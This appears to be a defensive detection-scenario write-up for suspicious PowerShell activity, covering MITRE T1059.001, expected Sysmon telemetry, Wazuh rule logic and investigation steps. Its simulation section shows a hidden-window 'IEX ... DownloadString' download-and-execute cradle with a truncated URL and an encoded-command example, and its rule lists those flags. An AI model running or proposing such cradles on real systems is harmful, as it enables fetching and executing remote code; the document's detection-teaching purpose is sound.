# Detection Scenario 02 – Suspicious PowerShell Execution

## Summary
Detection of potentially malicious or encoded PowerShell activity.

## MITRE ATT&CK
- **Tactic**: Execution
- **Technique**: T1059.001 – PowerShell

## Simulation
Examples (run in a controlled lab):

```powershell
powershell.exe -enc <base64>
powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://..."
```

## Expected Telemetry
- Sysmon Event ID 1 for `powershell.exe`
- Command-line logging (Event ID 4104 if Script Block Logging is enabled)
- Parent process (e.g. explorer, cmd, or unusual parent)

## Detection Logic
Custom Wazuh rule looking for:
- PowerShell with `-enc`, `-encodedcommand`, `-nop`, `-w hidden`, or download cradles
- High severity when combined with network connections

## Investigation Steps
1. Review full command line and decoded content if available.
2. Check parent/child process tree.
3. Look for subsequent network or file activity.
4. Document intent and potential impact.

## Skills Demonstrated
Process analysis, command-line inspection, detection engineering basics.
